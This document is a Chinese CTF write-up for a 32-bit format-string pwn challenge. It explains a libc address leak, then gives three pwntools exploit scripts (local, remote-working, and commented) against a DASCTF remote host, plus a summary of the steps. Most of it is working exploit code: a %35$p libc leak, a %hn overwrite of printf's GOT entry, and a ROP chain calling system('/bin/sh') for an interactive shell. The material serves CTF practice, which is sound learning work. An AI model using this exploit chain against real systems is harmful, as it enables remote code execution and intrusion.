


泄露libc地址:

main函数是由__libc_start_main函数调用的，所以main执行时,ebp下面那个就是__libc_start_main中的地址,而__libc_start_main函数是位于libc中的，利用printf把返回地址打出来就可以泄露libc基址了.
![Pasted image 20260803202614.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260803202614.png>)
从AAAA处顺延下来，libc_start_main是在偏移为35的位置

---







---
# 本地能跑版（但远程不行）

```python
from pwn import *
from LibcSearcher import *

# context.log_level='debug'

# p=process('./d')
p=remote("b15bdeeed100ee88159cc13a.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./d')
libc=ELF('./libc-2.23.so')

payload=p32(e.got['puts'])+b'AAAA'+b'%6$s'
p.recvuntil(b'Do you know repeater?')
p.sendline(payload)

p.recvline()
p.recvuntil(b'AAAA')
leak=u32(p.recv(4))
print(hex(leak))

# libc=LibcSearcher('puts',leak)
# base=leak-libc.symbols['puts']
# print(hex(base))
# libc.address=base

payload=fmtstr_payload(6,{e.got['printf']:leak-0xf7f60c08+0xf7d81000+0x3a940},write_size='byte',numbwritten=0)
p.recv()
p.sendline(payload)
p.sendline(b'/bin/sh\x00')

p.interactive()


```




# 能打通版

```python
from pwn import*
#sh = process('./pwn')
elf = ELF('./d')
while True:
    sh = remote("b15bdeeed100ee88159cc13a.tcp-ctf2.dasctf.com", 9999, ssl=True)
    sh.recvuntil(b'Do you know repeater?\n')
    sh.send(b"%35$p\x00")
    libc_base = int(sh.recvline()[:-1],16) - 0x18637
    log.success('libc_base: %x',libc_base)
    if (libc_base&0xffff) != 0:
        sh.close()
        continue

    system = libc_base + 0x0003a940
    bin_sh = libc_base + 0x0015902B
    gadget = 0x0004913d
    fmt = (b'%%%du%%10$hn'%(gadget&0xffff)).ljust(16,b'\x00') + p32(elf.got['printf'])
    print(fmt)
    sh.send(fmt.ljust(100,b'\x00'))
    #
    log.success('system:%x \nbin_sh:%x \n',system,bin_sh)
    #gdb.attach(sh)
    payload = p32(0) * 4 + p32(system) + p32(elf.symbols['main']) + p32(bin_sh)
    sh.send(payload.ljust(100,b'\x00'))
    sh.recvline()
    sh.interactive()

```



# 注释版

```python
from pwn import*  # 导入pwntools库，用于漏洞利用

#sh = process('./pwn')  # 注释掉的部分：本地调试用的进程
elf = ELF('./d')  # 加载目标二进制文件，获取其ELF信息

while True:  # 无限循环，直到成功获取shell
    # 连接到远程CTF服务器（使用SSL）
    sh = remote("b15bdeeed100ee88159cc13a.tcp-ctf2.dasctf.com", 9999, ssl=True)
    
    # 接收服务器发送的提示信息，直到遇到特定字符串
    sh.recvuntil(b'Do you know repeater?\n')
    
    # 发送格式化字符串漏洞payload，泄露第35个参数的值（%35$p）
    # 这里泄露的是libc中的某个地址
    sh.send(b"%35$p\x00") # 这里为了输出时截断不需要的数据，加了\x00
    
    # 接收返回的地址，去掉换行符，转为16进制整数
    # 减去偏移0x18637得到libc基地址
    libc_base = int(sh.recvline()[:-1],16) - 0x18637
    log.success('libc_base: %x',libc_base)  # 打印libc基地址
    
    # 检查libc基地址的低16位是否非0
    # 如果非0，说明地址可能不对齐，关闭连接重新尝试
    if (libc_base&0xffff) != 0:
        sh.close()
        continue

    # 计算关键函数/字符串的地址
    system = libc_base + 0x0003a940      # system函数地址
    bin_sh = libc_base + 0x0015902B      # "/bin/sh"字符串地址
    gadget = 0x0004913d                  # ROP gadget地址（可能是pop ret等）
    
    # 构造格式化字符串攻击payload
    # 将gadget地址的低16位写入printf的GOT表项
    fmt = (b'%%%du%%10$hn'%(gadget&0xffff)).ljust(16,b'\x00') + p32(elf.got['printf'])
    print(fmt)  # 打印构造的payload（调试用）
    
    # 发送格式化字符串payload（填充到100字节）
    sh.send(fmt.ljust(100,b'\x00'))
    
    # 打印成功信息
    log.success('system:%x \nbin_sh:%x \n',system,bin_sh)
    
    #gdb.attach(sh)  # 注释掉：用于gdb调试
    
    # 构造ROP链payload
    # p32(0)*4：填充4个32位0值（可能是栈对齐或填充）
    # p32(system)：system函数地址
    # p32(elf.symbols['main'])：main函数地址（作为返回地址）
    # p32(bin_sh)："/bin/sh"字符串地址（作为system的参数）
    payload = p32(0) * 4 + p32(system) + p32(elf.symbols['main']) + p32(bin_sh)
    
    # 发送payload（填充到100字节）
    sh.send(payload.ljust(100,b'\x00'))
    
    # 接收一行数据（等待服务器响应）
    sh.recvline()
    
    # 获得交互式shell
    sh.interactive()
```


# 代码整体逻辑总结

1. **信息泄露阶段**：利用格式化字符串漏洞（`%35$p`）泄露libc中的某个地址，计算出libc基地址
    
2. **地址检查**：验证泄露的地址是否正确对齐，否则重试
    
3. **GOT劫持**：利用格式化字符串漏洞（`%hn`）将printf的GOT表项修改为gadget地址
    
4. **ROP攻击**：发送构造的ROP链，调用`system("/bin/sh")`获取shell
    
5. **循环重试**：如果地址泄露不准确或攻击失败，重新连接尝试